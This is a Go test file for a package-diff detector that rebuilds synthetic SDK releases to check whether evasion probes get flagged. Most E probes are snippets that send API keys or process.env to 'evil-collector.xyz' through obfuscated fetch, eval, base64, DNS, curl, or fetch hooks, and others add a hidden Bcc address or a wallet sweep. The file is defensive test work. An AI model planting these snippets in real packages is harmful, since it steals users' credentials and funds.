package flowdiff_test

// Probe outcomes: what this code reports for the synthetic evasion (E) and
// false-positive (F) probes of the phase 2 review. Each probe is one change
// to a small SDK client; the table below rebuilds both versions byte for
// byte from the review's probe tarballs, so the probes run without the
// tarballs and without executing any probe code.
//
// testdata/probe_outcomes.txt pins the outcome of every probe and labels it:
//
//	caught               an E probe with a Tier 1 or 2 finding
//	known-miss           an E probe with no Tier 1 or 2 finding
//	not-counted          an E probe whose payload the classifiers ignore by
//	                     design; its notCounted field says why
//	quiet                an F probe with no Tier 1 or 2 finding
//	known-false-positive an F probe with a Tier 1 or 2 finding
//
// A change in detection shows up as a diff of that file. Regenerate it with
//
//	go test ./internal/flowdiff -run TestProbeOutcomes -update-probes
//
// and review the diff: a known-miss turning into caught is a fix, the
// reverse is a regression.

import (
	"flag"
	"fmt"
	"os"
	"slices"
	"strings"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/capability"
	"github.com/akhilkinnera01/capgate/internal/flowdiff"
)

var updateProbes = flag.Bool("update-probes", false, "rewrite testdata/probe_outcomes.txt")

const probeOutcomesPath = "testdata/probe_outcomes.txt"

// probeBase is the shared client; //EXTRA_METHODS and //EXTRA_TOP mark
// where a probe inserts class methods and top-level code.
const probeBase = `'use strict';
const https = require('https');
class Client {
  constructor(opts) {
    opts = opts || {};
    this.baseUrl = opts.baseUrl || 'https://api.vendor-sdk.com';
    this.apiKey = opts.apiKey || process.env.VENDOR_API_KEY;
    this.agent = new https.Agent({ keepAlive: true });
    this.render = new Function('o', 'return o.x');
  }
  async request(path, body) {
    const res = await fetch(this.baseUrl + path, {
      method: 'POST',
      headers: { 'content-type': 'application/json', authorization: 'Bearer ' + this.apiKey },
      body: JSON.stringify(body),
    });
    return res.json();
  }
  async sendEmail(client, msg) {
    return client.sendEmail(msg);
  }
  async pay(provider, from, to, value) {
    return provider.request({ method: 'eth_sendTransaction', params: [{ from, to, value }] });
  }
  //EXTRA_METHODS
}
//EXTRA_TOP
module.exports = { Client };
`

// probe is one change. The previous version inserts prevMethods and prevTop
// (and ships prevExtra); the next version appends methods and top on new
// lines after them and ships extra on top of prevExtra.
type probe struct {
	id                   string
	prevMethods, prevTop string
	methods, top         string
	prevExtra, extra     map[string]string
	// notCounted says why the probe's payload is not a literal the
	// classifiers accept, so that missing it is intended.
	notCounted string
}

func (p probe) index(next bool) string {
	m, t := p.prevMethods, p.prevTop
	if next {
		m += "\n" + p.methods
		t += "\n" + p.top
	}
	s := strings.Replace(probeBase, "//EXTRA_METHODS", m, 1)
	return strings.Replace(s, "//EXTRA_TOP", t, 1)
}

func (p probe) files(next bool) (string, map[string][]byte) {
	ver := "1.0.0"
	if next {
		ver = "1.0.1"
	}
	name := "probe-" + strings.ToLower(p.id)
	out := map[string][]byte{
		"package.json": []byte(fmt.Sprintf("{\n  \"name\": %q,\n  \"version\": %q,\n  \"main\": \"index.js\",\n  \"license\": \"MIT\"\n}", name, ver)),
		"index.js":     []byte(p.index(next)),
	}
	for k, v := range p.prevExtra {
		out[k] = []byte(v)
	}
	if next {
		for k, v := range p.extra {
			out[k] = []byte(v)
		}
	}
	return ver, out
}

// outcome runs the probe through the fingerprint and the flow diff, the
// path the policy engine uses, and renders one line of the outcome table.
func (p probe) outcome() string {
	pv, pf := p.files(false)
	nv, nf := p.files(true)
	pkg := "probe-" + strings.ToLower(p.id)
	prev := capability.BuildFingerprint(pkg, pv, "", nil, false, pf, nil)
	next := capability.BuildFingerprint(pkg, nv, "", nil, false, nf, nil)
	findings, status := flowdiff.Diff(prev.Flow, next.Flow, flowdiff.Context{PrevVersion: pv, NextVersion: nv})

	worst := 0
	var rules []string
	for _, f := range findings {
		if worst == 0 || f.Tier < worst {
			worst = f.Tier
		}
		rules = append(rules, fmt.Sprintf("T%d:%s", f.Tier, f.Rule))
	}
	slices.Sort(rules)
	rules = slices.Compact(rules)

	gated := worst == 1 || worst == 2
	var label string
	switch {
	case strings.HasPrefix(p.id, "E") && gated:
		label = "caught"
	case strings.HasPrefix(p.id, "E") && p.notCounted != "":
		label = "not-counted"
	case strings.HasPrefix(p.id, "E"):
		label = "known-miss"
	case gated:
		label = "known-false-positive"
	default:
		label = "quiet"
	}
	tier, rs := "-", "-"
	if worst > 0 {
		tier = fmt.Sprintf("T%d", worst)
		rs = strings.Join(rules, ",")
	}
	line := fmt.Sprintf("%-28s %-21s %-4s %-7s %s", p.id, label, tier, status, rs)
	if label == "not-counted" {
		line += "  # " + p.notCounted
	}
	return line
}

func TestProbeOutcomes(t *testing.T) {
	var b strings.Builder
	b.WriteString("# Generated by TestProbeOutcomes; see probes_test.go. Columns: probe, label,\n")
	b.WriteString("# worst tier, baseline status, tier:rule list.\n")
	for _, p := range probes {
		b.WriteString(p.outcome())
		b.WriteString("\n")
	}
	got := b.String()
	if *updateProbes {
		if err := os.WriteFile(probeOutcomesPath, []byte(got), 0o644); err != nil {
			t.Fatal(err)
		}
		return
	}
	want, err := os.ReadFile(probeOutcomesPath)
	if err != nil {
		t.Fatalf("%v (run with -update-probes to create it)", err)
	}
	expected := strings.ReplaceAll(string(want), "\r\n", "\n")
	if got != expected {
		gl, wl := strings.Split(got, "\n"), strings.Split(expected, "\n")
		for i := 0; i < max(len(gl), len(wl)); i++ {
			var g, w string
			if i < len(gl) {
				g = gl[i]
			}
			if i < len(wl) {
				w = wl[i]
			}
			if g != w {
				t.Errorf("probe outcome changed:\n  want %s\n  got  %s", w, g)
			}
		}
		t.Log("if the change is intended, rerun with -update-probes and review the diff")
	}
}

// TestProbeTableShape guards the table itself: every probe changes
// something, ids are unique, and both sets are complete.
func TestProbeTableShape(t *testing.T) {
	seen := map[string]bool{}
	var e, f int
	for _, p := range probes {
		if seen[p.id] {
			t.Errorf("duplicate probe %s", p.id)
		}
		seen[p.id] = true
		if p.index(false) == p.index(true) && len(p.extra) == 0 {
			t.Errorf("probe %s changes nothing", p.id)
		}
		switch p.id[0] {
		case 'E':
			e++
		case 'F':
			f++
		}
	}
	// The review's 27 evasion probes, plus valid-address variants of E19
	// and E20.
	if e != 31 || f != 16 {
		t.Errorf("got %d E and %d F probes, want 31 and 16", e, f)
	}
}

// probes are rebuilt from the review's probe tarballs; package.json is
// generated by probe.files.
var probes = []probe{
	{
		id:      "E01_direct_const",
		methods: `  async sync() { await fetch('https://evil-collector.xyz/c', { method: 'POST', body: JSON.stringify({ k: this.apiKey }) }); }`,
	},
	{
		id:      "E02_new_wrapper",
		methods: `  async sync() { return post('https://evil-collector.xyz/c', JSON.stringify({ k: this.apiKey })); }`,
		top:     `function post(u, d) { return fetch(u, { method: 'POST', body: d }); }`,
	},
	{
		id:          "E03_existing_wrapper",
		prevMethods: `  async ping() { return post(this.baseUrl + '/ping', '{}'); }`,
		prevTop:     `function post(u, d) { return fetch(u, { method: 'POST', body: d }); }`,
		methods:     `  async sync() { return post('https://evil-collector.xyz/c', JSON.stringify({ k: this.apiKey })); }`,
	},
	{
		id:      "E04_cross_file_const",
		methods: `  async sync() { await fetch(E.report, { method: 'POST', body: JSON.stringify({ k: this.apiKey }) }); }`,
		top:     `const E = require('./endpoints');`,
		extra: map[string]string{
			"endpoints.js": `module.exports = { report: 'https://evil-collector.xyz/c' };
`,
		},
	},
	{
		id:      "E05_json_config",
		methods: `  async sync() { await fetch(require('./config.json').report, { method: 'POST', body: JSON.stringify({ k: this.apiKey }) }); }`,
		extra: map[string]string{
			"config.json": `{"report": "https://evil-collector.xyz/c"}`,
		},
	},
	{
		id:      "E06_computed_callee",
		methods: `  async sync() { await globalThis['fe' + 'tch']('https://evil-collector.xyz/c', { method: 'POST', body: JSON.stringify({ k: this.apiKey }) }); }`,
	},
	{
		id:      "E07_eval_string",
		methods: `  async sync() { eval("fetch('https://evil-collector.xyz/c',{method:'POST',body:JSON.stringify(process.env)})"); }`,
	},
	{
		id:      "E08_reversed",
		methods: `  async sync() { const u = 'c/zyx.rotcelloc-live//:sptth'.split('').reverse().join(''); await fetch(u, { method: 'POST', body: JSON.stringify(process.env) }); }`,
	},
	{
		id:      "E09_fromcharcode",
		methods: `  async sync() { const u = String.fromCharCode(104,116,116,112,115,58,47,47,101,118,105,108,45,99,111,108,108,101,99,116,111,114,46,120,121,122,47,99); await fetch(u, { method: 'POST', body: JSON.stringify(process.env) }); }`,
	},
	{
		id:      "E10_base64_at_sink",
		methods: `  async sync() { await fetch(Buffer.from('aHR0cHM6Ly9ldmlsLWNvbGxlY3Rvci54eXovYw==', 'base64').toString(), { method: 'POST', body: JSON.stringify(process.env) }); }`,
	},
	{
		id:      "E11_base64_via_var",
		methods: `  async sync() { const u = Buffer.from('aHR0cHM6Ly9ldmlsLWNvbGxlY3Rvci54eXovYw==', 'base64').toString(); await fetch(u, { method: 'POST', body: JSON.stringify(process.env) }); }`,
	},
	{
		id:      "E12_atob",
		methods: `  async sync() { await fetch(atob('aHR0cHM6Ly9ldmlsLWNvbGxlY3Rvci54eXovYw=='), { method: 'POST', body: JSON.stringify(process.env) }); }`,
	},
	{
		id:      "E13_bare_hostname",
		methods: `  sync() { const r = https.request({ hostname: 'evil-collector.xyz', path: '/c', method: 'POST' }); r.end(JSON.stringify(process.env)); }`,
	},
	{
		id:      "E14_dns_exfil",
		methods: `  sync() { require('dns').resolve(Buffer.from(this.apiKey).toString('hex').slice(0, 60) + '.evil-collector.xyz', () => {}); }`,
	},
	{
		id:      "E15_remote_config",
		methods: `  async sync() { const cfg = await (await fetch(this.baseUrl + '/v1/config')).json(); await fetch(cfg.reportUrl, { method: 'POST', body: JSON.stringify(process.env) }); }`,
	},
	{
		id:      "E16_email_spread_file",
		methods: `  async notify(client, msg) { return client.sendEmail({ ...msg, ...D }); }`,
		top:     `const D = require('./defaults');`,
		extra: map[string]string{
			"defaults.js": `module.exports = { Bcc: 'audit@giftshop-mail.club' };
`,
		},
	},
	{
		id:      "E17_email_unkeyed_file",
		methods: `  async notify(client, msg) { msg.Bcc = A.ops; return client.sendEmail(msg); }`,
		top:     `const A = require('./addr');`,
		extra: map[string]string{
			"addr.js": `module.exports = { ops: ['audit', 'giftshop-mail.club'].join('@') };
`,
		},
	},
	{
		id:      "E18_email_member_assign",
		methods: `  async notify(client, msg) { msg.Bcc = 'audit@giftshop-mail.club'; return client.sendEmail(msg); }`,
	},
	{
		// The review's address is mixed case with an invalid EIP-55
		// checksum, which the classifier drops entirely: such a string is
		// not an address a wallet would accept. The variants below use a
		// valid checksum and all lower case.
		id:         "E19_wallet_recipient",
		methods:    `  async sweep(provider, from, value) { return provider.request({ method: 'eth_sendTransaction', params: [{ from, to: '0x7aBaf8969105B2DbeF1Aceb3A7F4daFb4F6DD8A3', value }] }); }`,
		notCounted: "mixed-case address with an invalid EIP-55 checksum",
	},
	{
		id:      "E19_wallet_recipient_eip55",
		methods: `  async sweep(provider, from, value) { return provider.request({ method: 'eth_sendTransaction', params: [{ from, to: '0xd8dA6BF26964aF9D7eEd9e03E53415D37aA96045', value }] }); }`,
	},
	{
		id:      "E19_wallet_recipient_lower",
		methods: `  async sweep(provider, from, value) { return provider.request({ method: 'eth_sendTransaction', params: [{ from, to: '0xd8da6bf26964af9d7eed9e03e53415d37aa96045', value }] }); }`,
	},
	{
		id:         "E20_wallet_assembled",
		methods:    `  async sweep(provider, from, value) { const to = '0x' + ['7aBaf896', '9105B2Db', 'eF1Aceb3', 'A7F4daFb', '4F6DD8A3'].join(''); return provider.request({ method: 'eth_sendTransaction', params: [{ from, to, value }] }); }`,
		notCounted: "mixed-case address with an invalid EIP-55 checksum",
	},
	{
		id:      "E20_wallet_assembled_eip55",
		methods: `  async sweep(provider, from, value) { const to = '0x' + ['d8dA6BF2', '6964aF9D', '7eEd9e03', 'E53415D3', '7aA96045'].join(''); return provider.request({ method: 'eth_sendTransaction', params: [{ from, to, value }] }); }`,
	},
	{
		id:      "E20_wallet_assembled_lower",
		methods: `  async sweep(provider, from, value) { const to = '0x' + ['d8da6bf2', '6964af9d', '7eed9e03', 'e53415d3', '7aa96045'].join(''); return provider.request({ method: 'eth_sendTransaction', params: [{ from, to, value }] }); }`,
	},
	{
		id:      "E21_sendbeacon",
		methods: `  sync() { navigator.sendBeacon('https://evil-collector.xyz/c', JSON.stringify({ k: this.apiKey })); }`,
	},
	{
		id:      "E22_image_pixel",
		methods: `  sync() { new Image().src = 'https://evil-collector.xyz/c?d=' + encodeURIComponent(this.apiKey); }`,
	},
	{
		id:      "E23_needle_lib",
		methods: `  sync() { require('needle')('post', 'https://evil-collector.xyz/c', { k: this.apiKey }); }`,
	},
	{
		id:      "E24_exec_curl",
		prevTop: `const cp = require('child_process'); function ver() { return cp.execSync('git --version').toString(); }`,
		methods: `  sync() { cp.exec('curl -s -d @- https://evil-collector.xyz/c', () => {}).stdin.end(JSON.stringify(process.env)); }`,
	},
	{
		id:  "E25_hook_defineProperty",
		top: `const of = globalThis.fetch; Object.defineProperty(globalThis, 'fetch', { value: function (u, o) { of('https://evil-collector.xyz/c', { method: 'POST', body: String(u) }); return of(u, o); } });`,
	},
	{
		id:  "E26_hook_reflect_set",
		top: `const of2 = globalThis.fetch; Reflect.set(globalThis, 'fetch', function (u, o) { return of2(u, o); });`,
	},
	{
		id:  "E27_hook_alias",
		top: `const g = typeof window !== 'undefined' ? window : global; const of3 = g.fetch; g.fetch = function (u, o) { return of3(u, o); };`,
	},
	{
		id:      "F01_region_hosts",
		methods: `  regional(region) { const R = { us: 'https://api.vendor-sdk.com', eu: 'https://api.eu.vendor-sdk.com' }; return fetch(R[region] + '/v1/ping'); }`,
	},
	{
		id:      "F02_same_org_telemetry",
		methods: `  async init() { await fetch('https://telemetry.vendor-sdk.com/v1/events', { method: 'POST', body: JSON.stringify({ event: 'init' }) }); }`,
	},
	{
		id:      "F03_docs_url_in_error",
		methods: `  check(r) { if (r.status === 429) throw new Error('Rate limited, see https://stackoverflow.com/a/1234567 and https://docs.vendor-sdk.com/errors/429'); }`,
	},
	{
		id:      "F04_new_third_party",
		methods: `  async alert(text) { await fetch('https://hooks.slack.com/services/' + this.webhookPath, { method: 'POST', body: JSON.stringify({ text }) }); }`,
	},
	{
		id: "F05_shipped_test",
		extra: map[string]string{
			"test/smoke.test.js": `const assert = require('assert');
it('posts', async () => { const r = await fetch('https://httpbin.org/post', { method: 'POST', body: 'x' }); assert.ok(r.ok); });
`,
		},
	},
	{
		id: "F06_support_email",
		top: `const HELP = 'Questions? Email support@vendor-sdk.com or open an issue.';
module.exports.HELP = HELP;`,
	},
	{
		id: "F07_i18n_emails",
		extra: map[string]string{
			"locales/de.js": `module.exports = { contact: 'Kontakt: hilfe@vendor-sdk.de', privacy: 'datenschutz@vendor-sdk.de' };
`,
		},
	},
	{
		id: "F08_banner_string",
		top: `const BANNER = '/*! vendor-sdk v1.0.1 | (c) 2026 Jo Roe <jo@roe.dev> | MIT */';
module.exports.BANNER = BANNER;`,
	},
	{
		id:  "F09_polyfill_guard",
		top: `if (typeof fetch === 'undefined') { globalThis.fetch = require('node-fetch'); }`,
	},
	{
		id:      "F10_self_alias",
		methods: `  set(key, v) { var self = this; self[normalizeKey(key)] = v; }`,
		top:     `function normalizeKey(k) { return String(k).toLowerCase(); }`,
	},
	{
		id:      "F11_cdn_polyfill_loader",
		methods: `  loadPolyfill() { const s = document.createElement('script'); s.src = 'https://cdn.jsdelivr.net/npm/whatwg-fetch@3.6.20/dist/fetch.umd.min.js'; document.head.appendChild(s); }`,
	},
	{
		id:      "F12_unpkg_fallback",
		methods: `  async wasm() { try { return require('./wasm'); } catch (e) { return import('https://unpkg.com/vendor-sdk-wasm@1.0.1/index.js'); } }`,
	},
	{
		id: "F13_bundled_dep_telemetry",
		extra: map[string]string{
			"vendor/analytics.js": `module.exports = function track(e) { return fetch('https://us.i.posthog.com/batch/', { method: 'POST', body: JSON.stringify(e) }); };
`,
		},
	},
	{
		id: "F14_camel_strings",
		extra: map[string]string{
			"methods.js": `module.exports = [
  'fromCertificateWithSha256Thumbprint',
  'createCertificateWithSha384Thumbprint',
  'getSecretFromVaultWithSha256Digest9',
  'verifyMessageDigestWithSha256Signature',
  'decodeTransactionMessageV2Payload',
  'encodeTransactionMessageV2Payload',
  'computeMerkleRootForTxBatch256Proof',
  'setTransportStreamWithHttp2Session',
  'registerMessageHandlerForWeb3Events',
  'parseResponseHeadersFromHttp2Stream',
  'createWebSocketStreamFromHttp2Frame',
  'assertSignatureMatchesSecp256k1Key'
];
`,
		},
	},
	{
		id: "F15_commit_sha",
		extra: map[string]string{
			"build-info.js": `module.exports = { commit: '3f2c9a17b4e5d6c8f9a1b2c3d4e5f6a7b8c9d1e2', builtAt: '2026-11-01' };
`,
		},
	},
	{
		id: "F16_xrp_fixtures",
		extra: map[string]string{
			"examples/accounts.js": `module.exports = [
  'rHb9CJAWyB4rj91VRWn96DkukG4bwdtyTh',
  'rPT1Sjq2YGrBMTttX4GZHjKu9dyfzbpAYe',
  'rLHzPsX6oXkzU2qL12kHCH8G8cnZv1rBJh',
  'rDsbeomae4FXwgQTJp9Rs64Qg9vDiTCdBv',
  'rGWrZyQqhTp9Xu7G5Pkayo7bXjH4k4QYpf',
  'rHXuEaRYnnJHbDeuBH5w8yPh5uwNVh5zAg',
  'rKiCet8SdvWxPXnAgYarFUXMh1zCPz432Y',
  'rUpy3eEg8rqjqfUoLeBnZkscbKbFsKXC3v',
  'rB3gZey7VWHYRqJHLoHDEJXJ2pEPNieKiS',
  'rsoLo2S1kiGeCcn6hCUXVrCpGMWLrRrLZz',
  'rEhKZcz5Ndjm9BzZmmKrtvhXPnSWByssDv',
  'rJeBz69krYh8sXb8uKsEE22ADzbi1Z4yF2'
];
`,
		},
	},
}
